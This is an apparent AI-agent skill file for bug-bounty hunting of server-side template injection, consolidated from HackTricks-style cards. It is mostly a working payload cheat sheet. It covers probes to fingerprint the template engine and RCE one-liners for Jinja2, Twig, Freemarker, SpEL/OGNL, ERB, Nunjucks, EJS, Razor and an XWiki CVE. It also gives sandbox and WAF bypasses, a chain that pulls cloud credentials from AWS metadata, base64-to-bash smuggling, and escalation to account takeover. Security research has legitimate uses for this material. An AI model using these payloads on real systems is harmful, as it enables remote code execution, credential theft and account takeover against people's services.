---
name: ssti
description: "Hunt server-side template injection (SSTI) across Jinja2 (Flask/Django), Twig (Symfony), Freemarker (Java), ERB (Rails), Spring, Velocity, Mako, Thymeleaf, Smarty. Detection probes use double-curly and dollar-curly math expressions evaluated server-side. Once an engine is fingerprinted, escalate to RCE via the engine-specific class-walker, callback-registrar, or Execute-utility patterns documented in disclosed reports. Detection patterns: error messages reveal engine, blank or numeric eval reveals expression mode. Targets: email templates, PDF/report generators, CMS preview features, error pages with user input. Use when hunting RCE via template rendering, when content shows engine fingerprints, when finding endpoints that compose strings with user input before render."
---

# ssti — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-ssti`, `bug-bounty §SSTI -- Server-Side Template Injection`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from ssti) ═══

## 14. SSTI — SERVER-SIDE TEMPLATE INJECTION
> Easy to detect, high payout ($2K–$8K). Direct path to RCE.

### Detection Payloads (try all)
```
{{7*7}}          → 49 = Jinja2 / Twig
${7*7}           → 49 = Freemarker / Velocity
<%= 7*7 %>       → 49 = ERB (Ruby)
#{7*7}           → 49 = Mako
*{7*7}           → 49 = Spring Thymeleaf
{{7*'7'}}        → 7777777 = Jinja2 (not Twig)
```

### RCE Payloads

**Jinja2 (Python/Flask):**
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**Twig (PHP/Symfony):**
```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**ERB (Ruby):**
```ruby
<%= `id` %>
```

### Where to Test
```
Name/bio/description fields, email templates, invoice name, PDF generators,
URL path parameters, search queries reflected in results, HTTP headers reflected
```

---

## Related Skills & Chains

- **`rce`** — SSTI is the easiest path to RCE on Python/Ruby/PHP/Java stacks because the template language already exposes the runtime. Chain primitive: Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` or Freemarker `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` → unauthenticated RCE as the rendering worker. Always escalate fingerprint → class-walker → cmd exec.
- **`xss`** — When the template engine sandboxes the runtime (or you only get the rendered output back as HTML), the same `{{7*7}}` reflection often still yields stored XSS. Chain primitive: sandboxed Jinja2 SSTI without escapes → inject `<script>` into rendered email template → stored XSS hitting every recipient who views the message.
- **`ssrf`** — Template engines often expose URL fetchers/filters before they expose the runtime, giving you SSRF before RCE. Chain primitive: Twig `{{ include('http://169.254.169.254/latest/meta-data/iam/security-credentials/') }}` or Jinja2 with `url_for`/custom filters → AWS metadata exfil → cloud creds.
- **`file-upload`** — Office docs, SVGs, and email templates uploaded by the user are common SSTI surfaces (the server re-renders them). Chain primitive: upload a DOCX whose `word/document.xml` contains `${T(java.lang.Runtime).getRuntime().exec("id")}` to a Velocity/Freemarker-driven mail-merge → RCE.
- **`security-arsenal`** — Reach for the engine-specific escape payload tree: Jinja2 class-walker variants (`__subclasses__()[N]` index hunting), Twig `_self.env` registerUndefinedFilterCallback, Freemarker `?new()` Execute, ERB backticks, Velocity `$class.inspect`, Smarty `{php}...{/php}`, plus the WAF-bypass variants (`{{request|attr('application')|...}}`, Unicode escapes, `{%print(...)%}`).
- **`triage-validation`** — Apply the Pre-Severity Gate before claiming Critical RCE. A `{{7*7}} → 49` reflection inside a sandboxed engine (e.g., Twig sandbox mode, Jinja2 SandboxedEnvironment with no escape) is Medium SSTI, not Critical RCE. Prove `id`/OOB DNS callback with a unique marker before writing the report.

---

# ═══ Part 2 — Field notes (from bug-bounty) ═══

## SSTI -- Server-Side Template Injection

### Detection Payloads
```
{{7*7}}          -> 49 = Jinja2 / Twig / generic
${7*7}           -> 49 = Freemarker / Pebble / Velocity
<%= 7*7 %>       -> 49 = ERB (Ruby)
#{7*7}           -> 49 = Mako / some Ruby
*{7*7}           -> 49 = Spring (Thymeleaf)
{{7*'7'}}        -> 7777777 = Jinja2 (Twig gives 49)
```

### Where to Test
- Name/bio/description fields (profile pages)
- Email templates (invoice name, username in confirmation email)
- Custom error messages
- PDF generators (invoice, report export)
- URL path parameters
- Search queries reflected in results

### Jinja2 -> RCE (Python / Flask)
```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

### Twig -> RCE (PHP / Symfony)
```php
{{["id"]|filter("system")}}
```

### Freemarker -> RCE (Java)
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

### ERB -> RCE (Ruby on Rails)
```ruby
<%= `id` %>
```

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-injection.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

**What this skill now covers.** Server-side template and expression injection end-to-end — detection canaries, per-engine fingerprinting, RCE/file-read/SSRF escalation, and sandbox/WAF bypasses — across Python, PHP, Java, Node, Ruby, .NET and Go engines, plus adjacent server-side transform injection (XSLT).

**Grouped index of folded cards** (scan this first):

- **Start here — cross-engine router**
  - *Server-Side Template Injection (SSTI)* — master card: the `{{7*7}}`/`${7*7}`/`@(2+2)` probe matrix, a 44-engine identification tree, per-engine RCE gadgets, and recent CVEs (XWiki 2025-24893, Phoenix HEEx, Magento StyleSmuggler). Route from here to the engine cards.
- **Engine-specific deep dives**
  - *Jinja2 SSTI (Python/Flask)* — source-vs-data doctrine, object-walking (`__subclasses__`/`__globals__`), no-builtins gadgets (cycler/lipsum), sandbox + filter bypasses, Fenjing.
  - *EL / SpEL / OGNL (Java)* — JSP/JSF/Struts/Spring expression eval, reflection class-walk to Runtime/ProcessBuilder, Spring Cloud Function CVE-2022-22963, header-sourced SpEL.
- **Adjacent transform injection**
  - *XSLT Server-Side Injection* — stylesheet-processor fingerprinting, file read/write, SSRF/port-scan, PHP/Java/.NET extension-function RCE, parser-asymmetry bypasses.

**Overlap & dedup (nothing deleted — read guidance only):**
- The folded *SSTI (master)* and *Jinja2* cards fully subsume the detection payloads and Jinja2/Twig/Freemarker/ERB RCE one-liners in **Part 1** and **Part 2** above. Treat the cards as **primary** for payloads and fingerprinting; treat Parts 1–2 as the quick-glance cheat-sheet (**supplementary**).

**Strictly broader — go to the card:**
- For engine coverage, fingerprint discrimination, CVEs and context→ATO escalation, the *SSTI (master)* card is far broader/newer than Parts 1–2; use it whenever the engine is unknown or not one of the six in the legacy notes.

## Cross-references (full text lives in the sibling skill)

- `client-side-template-injection-csti.md` — primary home: `xss` skill
- `commons-text-string-interpolation.md` — primary home: `rce` skill
- `less-code-injection.md` — primary home: `rce` skill
- `pocs-and-polygloths-cheatsheet.md` — primary home: `misc` skill
- `web-vulns-list.md` — primary home: `misc` skill

## Cards

<!-- card:el-expression-language.md -->
### ▸ EL / SpEL / OGNL Expression Language Injection
*source: `methodology/cards/vuln/el-expression-language.md`*

# EL / SpEL / OGNL Expression Language Injection

`pentesting-web/ssti-server-side-template-injection/el-expression-language.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssti-server-side-template-injection/el-expression-language.md)

> Java Expression Language (EL/SpEL/OGNL) injection evaluates attacker expressions server-side, escalating from arithmetic probes to class-walking reflection RCE, file read, and framework-config SpEL sinks like Spring Cloud Function routing.

## Fire when you see (fingerprints)
- .jsp / .jsf file extensions, "Servlet" in headers, Java stack traces
- JavaEE/JSF/JSP/CDI apps, Spring Framework (Security, Data), SpEL API usage
- Thymeleaf th:href/th:title attributes, OGNL in Apache Struts
- Spring Cloud Function endpoint /functionRouter accepting spring.cloud.function.routing-expression header
- Spring Cloud Gateway route filters with #{...} arguments


## Detection
- Arithmetic probe: {5*5} evaluates to 25 (or [25])
- Burp detection string: gk6q${"zkz".toString().replace("k","x")}doap2 returns igk6qzxzdoap2
- Blind sleep vector: OGNL ...@java.lang.Thread@sleep(10000)... for 10s delay
- J2EEScan INJPARAM reflection vector substituting response body with param + integer sum
- Non-destructive SpEL check: T(java.net.InetAddress).getByName("<uniq>.<oast>") and compare to a real function-name header


## Exploitation
- Class access and reflection: {"".getClass().forName("java.util.Date")}, list methods via getMethods()
- RCE via Runtime: {"".getClass().forName("java.lang.Runtime").getRuntime().exec("...")}
- RCE via ProcessBuilder getDeclaredConstructors()[1].newInstance(<cmd array>).start()
- RCE via ScriptEngineManager eval of JavaScript invoking Runtime/ProcessBuilder
- SpEL type-reference RCE: T(java.lang.Runtime).getRuntime().exec('...'), T(org.springframework.util.StreamUtils).copy(... getInputStream(), ... getOutputStream()) to return output
- OGNL Struts: set #_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS then Runtime exec / file read / dir listing writing to ServletActionContext response writer
- Remote File Inclusion / file read via new java.io.File + FileInputStream reading /etc/passwd; directory listing via File.listFiles()
- Spring Cloud Function CVE-2022-22963: POST /functionRouter with spring.cloud.function.routing-expression header evaluated in StandardEvaluationContext


## Escalation
- Expression eval -> reflection class-walk -> Runtime/ProcessBuilder RCE
- Authorization bypass: ${pageContext.request.getSession().setAttribute("admin", true)} ; ${request...setAttribute} to set privileged session attrs
- Env/var disclosure: T(java.lang.System).getenv(), applicationScope/sessionScope/initParam/param.X inspection, ${user}/${password} custom vars
- File read -> RFI/LFI -> credential harvest


## Bypasses
- Bypass getClass with map-style access: ""["class"]
- HTML-entity injection inside Thymeleaf template: <a th:href="${''.getClass().forName('java.lang.Runtime')...}">
- URL-encoded OGNL payloads (%23 for #, %40 for @) to pass through request parsing
- Spring EL WAF bypass techniques (h1pmnh writeup)
- StandardEvaluationContext allows T(...) type refs/constructors/beans; SimpleEvaluationContext does not - writable config/property endpoints remain the SpEL path when headers are hardened


## Payloads
```
{5*5}
{"".getClass().forName("java.lang.Runtime").getRuntime().exec("curl http://127.0.0.1:8000")}
T(java.lang.Runtime).getRuntime().exec('ping my-domain.com')
''.class.forName('java.lang.Runtime').getRuntime().exec('calc.exe')
${"".getClass().forName("java.lang.Runtime").getMethods()[6].invoke("".getClass().forName("java.lang.Runtime")).exec("calc.exe")}
${pageContext.request.getSession().setAttribute("admin", true)}
POST /functionRouter  with header  spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("touch /tmp/pwned")
T(java.net.InetAddress).getByName("<uniq>.<oast>")  (non-destructive SpEL probe)
gk6q${"zkz".toString().replace("k","x")}doap2
```


## Tools
- Spring EL / SpEL: SpelExpressionParser lab (local Main.java with spring-expression jars)
- marcin33/hacking spel-injections.txt
- PayloadsAllTheThings SSTI tools
- J2EEScan


## Notes
- Feature/character availability is EL-version dependent; some characters may be disallowed
- SpEL injection can come from framework config values supplied in a request, not just app code - evaluation context (Standard vs Simple) determines exploitability
- CVE-2022-22963 fixed in Spring Cloud Function 3.1.7/3.2.3; current versions use SimpleEvaluationContext for headers but StandardEvaluationContext for property-set expressions
- Apache Commons Text ${prefix:key} lookup interpolation is distinct from SpEL
- CVE-2022-22947 relates to SpEL casting and evil beans via gateway actuator


## Related
- network-services-pentesting/pentesting-web/spring-actuators.md#spring-cloud-function-routing-expressions-in-properties
- network-services-pentesting/pentesting-web/spring-actuators.md#spring-cloud-gateway-actuator-route-definitions-evaluated-as-spel
- commons-text-string-interpolation.md
- ognl-injection / Apache Struts

---

<!-- card:jinja2-ssti.md -->
### ▸ Jinja2 Server-Side Template Injection
*source: `methodology/cards/vuln/jinja2-ssti.md`*

# Jinja2 Server-Side Template Injection

`pentesting-web/ssti-server-side-template-injection/jinja2-ssti.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssti-server-side-template-injection/jinja2-ssti.md)

> When an attacker controls Jinja2 template SOURCE (not just a value passed to a fixed template), object-walking from always-reachable globals reaches <class 'object'>.__subclasses__() or global __builtins__ to read/write files and achieve RCE.

## Fire when you see (fingerprints)
- Flask/Python app using render_template_string or jinja2.Template on attacker-influenced input
- Math canary {{7*7}} returns 49 (or {{7*'7'}} => 7777777 for Jinja/Twig distinction)
- Error tracebacks mentioning jinja2, SandboxedEnvironment, or Template
- Reflected template syntax {{ }} / {% %} that evaluates server-side
- Data-processing/dataset services resolving attacker paths (fsspec reference:// / data: protocols)


## Detection
- Inject {{7*7}} and {% print(7*7) %} / {% if 7*7==49 %}OK{% endif %} and look for evaluated 49/OK
- {% debug %} (if Debug Extension enabled) dumps context, available filters and tests
- {{ config }} dumps all Flask config/env variables
- Determine SandboxedEnvironment vs plain jinja2.Template — sandbox may block object-walking payloads
- Blind/boolean primitive: {% if 'uid=' in lipsum.__globals__['os'].popen('id').read() %}YES{% endif %}


## Exploitation
- Reach object class via a base object then __base__ / __mro__[-1] / mro()[-1]: e.g. ().__class__.__base__, dict.mro()[-1]
- Call __subclasses__() to enumerate all loaded classes, then index the file class (read/write) or subprocess.Popen (RCE)
- {{''.__class__.mro()[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0]}}
- Index-free RCE: iterate subclasses matching 'warning' then x()._module.__builtins__['__import__']('os').popen(cmd).read()
- Without <class object>: from request/config globals reach __globals__.__builtins__.__import__('os') or config.__class__.from_envvar.__globals__
- Bare Template() globals (no config/request): abuse lipsum, cycler, joiner, namespace — e.g. lipsum.__globals__['os'].popen('id').read()
- Evil-config RCE: write /tmp/evilconfig.cfg with RUNCMD=check_output, config.from_pyfile(), then config['RUNCMD'](cmd,shell=True)
- fsspec deferred sink: reference://*::data:application/json,<spec> renders templates/key/url fields with jinja2.Template; {{7*7}} canary in key shows untrusted path reaches Jinja


## Escalation
- Arbitrary file read/write -> RCE -> reverse shell (popen python3 socket one-liner)
- Leak secrets via {{ config }} / env dump before RCE
- Deferred/background RCE via protocol-to-template trust boundary in data pipelines


## Bypasses
- Statement tags when {{ }} blocked: {% print %}, {% with %}, {% if %}, {% set %}, {% for %}
- Access attrs without quotes/_/[/]: request|attr('__class__'), request['\x5f\x5fclass\x5f\x5f'], attr(["_"*2,'class','_'*2]|join)
- Pull forbidden strings from request.headers/args/query_string: request|attr(request.args.c) with ?c=__class__
- Without {{ . [ ] }} _ : {%with a=request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|...%}{%print(a)%}{%endwith%}
- ${IFS} to replace spaces in shell command; base64 | base64 -d | bash to smuggle payloads
- safe filter to bypass Flask HTML auto-escaping: {{'<script>...'|safe}}
- Fenjing tool auto-fuzzes filters to find bypasses


## Payloads
```
{{7*7}}
{{config}}
{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}
{{ dict.mro()[-1].__subclasses__()[276](request.args.cmd,shell=True,stdout=-1).communicate()[0].strip() }}
{% print(lipsum.__globals__['os'].popen('id').read()) %}
{{ config.__class__.from_envvar.__globals__.__builtins__.__import__('os').popen('ls').read() }}
{{ config.__class__.from_envvar.__globals__.import_string('os').popen('ls').read() }}
request|attr(request.args.c) &c=__class__
```


## Tools
- Fenjing (github.com/Marven11/Fenjing) — WAF-bypass fuzzer/interactive console for Jinja SSTI
- PayloadsAllTheThings SSTI


## Notes
- Core requirement is control over template SOURCE, not merely a value interpolated into a fixed template
- A real SandboxedEnvironment enforces attribute restrictions that plain jinja2.Template does not
- Subclass indices (e.g. [40],[396],[276]) are environment-dependent — prefer name-matching (warning) over fixed indices
- Dataset Viewer later allowlisted only hf/s3/zip/file/local, excluding the reference/data route


## Related
- ssti-server-side-template-injection (index)
- generic-methodologies-and-resources/python/bypass-python-sandboxes
- XSS (via safe filter)

---

<!-- card:ssti-server-side-template-injection.md -->
### ▸ Server-Side Template Injection (SSTI)
*source: `methodology/cards/vuln/ssti-server-side-template-injection.md`*

# Server-Side Template Injection (SSTI)

`pentesting-web/ssti-server-side-template-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssti-server-side-template-injection/README.md)

> When request data, stored user content, or a string built from either becomes the SOURCE compiled by a template engine (Template()/from_string()/render of a user-controlled template name), an attacker injects template directives that the server evaluates — leading from expression evaluation to full RCE, file read, SSRF, context/secret disclosure, and account takeover.

## Fire when you see (fingerprints)
- Reflected or stored input appears in a rendered page/email/PDF/invoice/report where template-shaped probes change output
- Math probe {{7*7}} renders 49 (Jinja2/Twig/Nunjucks/Freemarker/Tornado/Jinjava), {{7*'7'}} -> 7777777 (Jinja2/Tornado) vs 49 (Twig/Freemarker)
- ${7*7}=49 (Freemarker/Thymeleaf/Spring EL/Java EL), <%= 7*7 %>=49 (ERB/Mojolicious/ASP/EJS), @(2+2) success (.NET Razor), #{7*7}=49 (Pug/Jade, legacy Freemarker)
- Error strings naming the engine on {{7/0}}/${7/0}/<%= 7/0 %>; 'Instantiating freemarker.template.utility.Execute is not allowed' = Freemarker SAFER_RESOLVER
- Engine objects leaking: {{_self}}/{{_self.env}} (Twig), {{config}}/{{settings.SECRET_KEY}} (Jinja2/Flask), com.hubspot.content.hubl.context.TemplateContextRequest (HuBL/Jinjava)
- Liquid fingerprint {{ 4 | plus: 2 }}=6; Scriban {{ 'a' * 5 }}=aaaaa, {{ date.now }}; Handlebars {{7*7}}=Error
- Code patterns in source review: environment.from_string(request...), Template(user_input), render params[:template], render inline:, res.render(view, req.query/req.body) (EJS), EEx.compile_string (Phoenix HEEx)
- Features that compose strings before render: report builders, notification/mail-template editors, CMS preview, invoice/export generators, error pages reflecting input
- XWiki footer 'XWiki Debian 15.10.x' + /xwiki/bin/view/Main/SolrSearch?media=rss&text= (CVE-2025-24893)
- Exposed Phoenix LiveView Storybook/component explorer/playground with /live/websocket traffic (psb-assign events)


## Detection
- Fuzz the field with the polyglot ${{<%[%'"}}%\ and diff response vs benign data; look for thrown errors, missing/altered reflection, or evaluated output
- Plaintext context: submit {{7*7}}, ${7*7}, <%=7*7%>, #{7*7}, @(2+2) and check whether the arithmetic is evaluated (distinguishes SSTI from reflected XSS)
- Division-by-zero error probes ${7/0} {{7/0}} <%= 7/0 %> to force an engine-naming stack trace
- Discriminator probes to pin the engine: {{7*'7'}} (7777777 Jinja/Tornado vs 49 Twig/Freemarker), {{foobar}} (Nothing=Jinja/Twig, Error=Tornado/Handlebars), #{7*7} echoed literally vs evaluated
- Code context: mutate a parameter used in an expression (e.g. greeting=data.username}}hello) to see dynamic vs fixed output
- Stored/second-order: write a unique non-destructive canary in request A, trigger the downstream render workflow in request B (preview/export/send/background job), correlate output; use DNS/HTTP callback when the sink is blind
- Reload the editor before trusting a preview — a save response alone does not prove persistence
- Use the Template Injection Table polyglots and TInjA/SSTImap/Tplmap to auto-classify the 44 common engines


## Exploitation
- Jinja2 (Python): RCE without __builtins__ via {{ cycler.__init__.__globals__.os.popen('id').read() }} (also joiner/namespace, or self._TemplateReference__context.*); leak {{config}}/{{settings.SECRET_KEY}}
- Twig (PHP): {{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}; {{['id']|filter('system')}}; file read {{'/etc/passwd'|file_excerpt(1,30)}}; constant('PHP_VERSION') to confirm PHP eval under sandbox
- Smarty (PHP): {system('ls')}, {php}echo `id`;{/php} (v<3), writeFile webshell gadget
- Freemarker (Java): <#assign ex='freemarker.template.utility.Execute'?new()>${ex('id')}; sandbox-bypass via classloader->ObjectWrapper->Execute (<2.3.30)
- Freemarker ?api built-in when ?new blocked (SAFER_RESOLVER/ALLOWS_NOTHING_RESOLVER): obj?api.class.getResourceAsStream for classpath/file read, build URI for file:// and http(s):// SSRF, reach RCE via a public static Gson field -> fromJson to instantiate Execute
- Spring/Thymeleaf/Spring EL/OGNL (Java): *{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}; Thymeleaf expression preprocessing __${...}__ ; Spring view manipulation __${...}__::.x
- Java generic: ${T(java.lang.Runtime).getRuntime().exec('...')}, ${T(java.lang.System).getenv()}; char-concat encoding of 'cat /etc/passwd' to dodge quote filters
- Velocity (Java): $class.inspect/forName Runtime.exec chain reading process stdout; Pebble old getClass().forName('java.lang.Runtime'); new Pebble (1).TYPE.forName(...).methods[6].invoke RCE
- Jinjava/HuBL (Java-HubSpot): {{'a'.getClass().forName('javax.script.ScriptEngineManager').newInstance().getEngineByName('JavaScript').eval("...ProcessBuilder...")}}
- Groovy (Java): @groovy.transform.ASTTest(value={assert java.lang.Runtime.getRuntime().exec(cmd)})def x; base64/byte-array obfuscated this.evaluate variants
- XWiki SolrSearch (CVE-2025-24893): unauth GET /xwiki/bin/view(or get)/Main/SolrSearch?media=rss&text=}}}{{async async=false}}{{groovy}}println('id'.execute().text){{/groovy}}{{/async}} — output in RSS <title>
- Node engines — Jade/Pug: #{root.process.mainModule.require('child_process')...}; Nunjucks: {{range.constructor('return global.process.mainModule.require(...)execSync...')()}}; Handlebars prototype/with-block gadget; JsRender server {{:...constructor._load('child_process')...}}
- EJS render-options injection: settings[view options][outputFunctionName] (CVE-2022-29078) / client+escapeFunction gadget concatenated into compiled source; delimiter=NotExists to confirm; cache=0 forces recompile in prod
- vm2/isolated-vm escape: ={{ (function(){const require=this.process.mainModule.require;return require('child_process').execSync('id').toString();})() }}
- ERB/Slim (Ruby): <%= system('id') %>, <%= `ls /` %>, <%= File.open('/etc/passwd').read %>, Slim { %x|env| }; Rails render params[:template]/file:/inline: path-traversal (CVE-2016-0752 log poisoning)
- Python Tornado {{os.system('whoami')}} (import os); Mako <% import os %>${os.popen('id').read()}
- Razor/.NET: @System.Diagnostics.Process.Start('cmd.exe','/c ...'); reflection Assembly.LoadFile/Load(byte[]) to bypass blacklists (CVE-2024-9150)
- ASP classic: <%= CreateObject('Wscript.Shell').exec('powershell ...').StdOut.ReadAll() %>
- Phoenix LiveView HEEx: quote-breakout foo" pwned={elem(System.cmd('sh',['-c','id']),0)} a=" injected via psb-assign websocket event (CVE-2026-8467)
- Go text/template: {{ .System "ls" }} if object exposes a command method; {{.}} dumps struct, html/template define/template trick to bypass encoding
- LESS CSS preprocessor: @import (inline) fetches attacker-selected content into compiled CSS


## Escalation
- Expression evaluation -> OS command execution (RCE) via the engine-specific class-walker / Runtime.exec / child_process / Process.Start gadget
- Sandbox-blocked RCE -> enumerate readable template context: Twig {{_context|json_encode}} then {{users[0].password_hash}}/{{users[0].reset_token}}; Liquid/Scriban/Fluid enumerate user/customer/order/shop/settings for other-tenant data
- Disclosed reset_token/magic-link in context -> trigger forgot-password to mint a live token, render the victim record through the stored template, redeem token without mailbox = ACCOUNT TAKEOVER (verify single-use/expiry/original password)
- Stored template + object-selector -> vary only the preview object_id (invoice/customer/document) to break object-level AND tenant-level isolation
- Freemarker ?api -> classpath/file read -> SSRF (file:// and http(s)://) -> RCE via found Gson gadget
- XWiki RCE -> read /etc/xwiki/hibernate.cfg.xml hibernate.connection.password as a password-reuse lead (SSH only if auth actually succeeds; NoNewPrivileges blocks local SUID)
- StyleSmuggler (Magento/Adobe Commerce CVE-2026-75650): poison report/log/session/request-header/custom-option file; code runs when Magento renders the 'Payment Transaction Failed Reminder' email or via GraphQL styles — no email delivery/open needed


## Bypasses
- Filter on ${...}: try #{...}, *{...}, @{...}, ~{...}
- Quote/space filters: char-by-char T(java.lang.Character).toString(n).concat(...); $IFS or \x20 for spaces in Twig filter payloads
- Twig warning suppression for automated exploitation: {{['error_reporting','0']|sort('ini_set')}}
- Freemarker ?new blocked by TemplateClassResolver -> use ?api built-in (needs api_builtin_enabled / BeansWrapper; probe obj?has_api and obj?api.class.name)
- EJS outputFunctionName identifier-check (3.1.7) -> switch to client+escapeFunction gadget; Express 5 simple query parser -> send nested object as JSON/urlencoded body
- vm2/isolated-vm: reach this.process.mainModule.require even when 'Execute Command' nodes disabled
- Go html/template auto-encoding -> {{define "T1"}}payload{{end}}{{template "T1"}} invocation trick
- Jinja sandbox -> payloads not depending on __builtins__ (cycler/joiner/namespace __globals__)


## Payloads
```
{{7*7}} / {{7*'7'}} / ${7*7} / <%= 7*7 %> / #{7*7} / @(2+2)  (detection+fingerprint)
{{ cycler.__init__.__globals__.os.popen('id').read() }}  (Jinja2 no-builtins RCE)
{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('id')}}  (Twig RCE)
<#assign ex='freemarker.template.utility.Execute'?new()>${ ex('id')}  (Freemarker RCE)
*{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}  (Spring EL RCE)
/xwiki/bin/view/Main/SolrSearch?media=rss&text=%7D%7D%7D%7B%7Basync%20async%3Dfalse%7D%7D%7B%7Bgroovy%7D%7Dprintln("id".execute().text)%7B%7B%2Fgroovy%7D%7D%7B%7B%2Fasync%7D%7D%20  (CVE-2025-24893, URL-encode all, %20 not +)
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}  (Nunjucks)
GET /page?settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('id');s  (EJS CVE-2022-29078)
<%= system('id') %> / <%= `ls /` %>  (ERB)
foo" pwned={elem(System.cmd("sh",["-c","id"]),0)} a="  (Phoenix HEEx)
{{_context|json_encode}} then {{users[0].reset_token}}  (Twig context->ATO)
@System.Diagnostics.Process.Start("cmd.exe","/c echo RCE > C:/Windows/Tasks/test.txt");  (Razor)
```


## Tools
- TInjA (github.com/Hackmanit/TInjA) polyglot SSTI/CSTI scanner
- SSTImap (github.com/vladko312/sstimap)
- Tplmap (github.com/epinna/tplmap) --os-shell
- Template Injection Table (github.com/Hackmanit/template-injection-table) 44-engine polyglots
- PayloadsAllTheThings SSTI collection; SecLists template-engines-special-vars.txt; carlospolop Auto_Wordlists ssti.txt
- try.freemarker.apache.org for payload testing


## Notes
- Core doctrine: template SOURCE vs template DATA — passing request data as a value to render() is NOT SSTI; Jinja does not re-compile template syntax inside a value. Vuln only when request data/stored content/concatenated string becomes the compiled source, or when input picks the template name/file.
- A successful write does not prove execution — always trigger and confirm the downstream render stage; use OOB callback for blind sinks.
- Sandbox = allow/deny policy, not proof data is safe: even without RCE, exposed hashes/salts/API keys/session IDs/reset tokens are independent impact paths.
- Related BlackHat-15 PDF 'SSTI: RCE For The Modern Web App' is bundled with the page.


## Diagrams to review (not in text)
- `../../images/image (9).png` — Identification-by-payloads cheat table (0xAwali 'Template Engines Injection 101'): maps probe payloads to expected responses across many engines — use to pin the engine from a single response; text lists only a few of these mappings
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (9).png
- `../../images/image (7).png` — Cross-engine comparison chart for additional Java template syntax and payloads not fully restated in prose
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (7).png
- `../../images/image (6).png` — Cross-engine comparison chart of additional PHP engine fingerprints/payloads
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (6).png
- `../../images/image (1) (1).png` — Cross-engine comparison of additional Node.js template markers/payloads
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1) (1).png
- `../../images/image (1) (1) (1).png` — Second Node.js engine comparison image with further markers
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1) (1) (1).png
- `../../images/image (4).png` — Cross-engine comparison of other Ruby engine behaviors and payload styles
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (4).png
- `../../images/image (5).png` — Second Ruby engine comparison image
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (5).png
- `../../images/image (2) (1).png` — Cross-engine comparison of additional Python template engines
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (2) (1).png
- `../../images/image (3) (1).png` — Second Python engine comparison image
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (3) (1).png
- `../../images/image (8).png` — Go template engine detection/payload comparison image (width 375)
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (8).png


## Related
- pentesting-web/ssti-server-side-template-injection/jinja2-ssti.md
- pentesting-web/ssti-server-side-template-injection/el-expression-language.md
- generic-methodologies-and-resources/python/bypass-python-sandboxes
- pentesting-web/server-side-javascript-injection.md
- pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md
- pentesting-web/reset-password.md / account-takeover.md
- pentesting-web/xs-search/css-injection/less-code-injection.md
- network-services-pentesting/pentesting-web/flask.md
- CSTI (client-side template injection) — CSP-bypass sibling



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Rails render-to-RCE exploitation METHOD is weakened to a one-liner. Raw gives a concrete modern technique the card drops: detection probes GET /<route>/%2f and /%2fproc%2fself%2fcomm (dev error page shows `render params`, body contains `ruby`), and the Metasploit RCE path of uploading ERB as a multipart file so Rails keeps it as a Tempfile then rendering that file via its /proc/self/fd path. Card should add: current Rails no longer allows the old filesystem-search log-poisoning, so the multipart-Tempfile + %2fproc%2fself%2fcomm oracle is the usable vector.
- Phoenix LiveView HEEx exploitation delivery is named but not operable from the card. Raw documents how to actually fire it: fetch page/iframe, extract cookie+CSRF+data-phx-session+data-phx-static+Phoenix DOM IDs, convert http->ws, join parent/child LiveView topics, and send the five-field channel frame [join_ref,msg_ref,topic,event,payload] with the nested psb-assign payload. Card only says 'injected via psb-assign websocket event' — a hunter couldn't reproduce without the frame/topic-join mechanics.


## Engine identification tree (transcribed from the flagged chart, read 2026-12-03)
_0xAwali "Template Engines Injection 101" — walk these probes top-down; the matching branch names the engine:_
- `D{{="O"}}T` renders `DOT` ⇒ **doT** (JS)
- `#{7*7}` (`P#{XXXXXXX}ug`) ⇒ **Pug**
- `[[${session}]]` (`Thym[[${session}]]eleaf`) ⇒ **Thymeleaf**
- `{XXXXXXX}` (`Dus{XXXXXXX}tjs`) ⇒ **Dust.js**
- `{"ar"}` (`Sm{"ar"}ty`) ⇒ **Smarty** (PHP)
- `{var $X="tt"}{$X}` (`La{...}e`) ⇒ **Latte** (PHP)
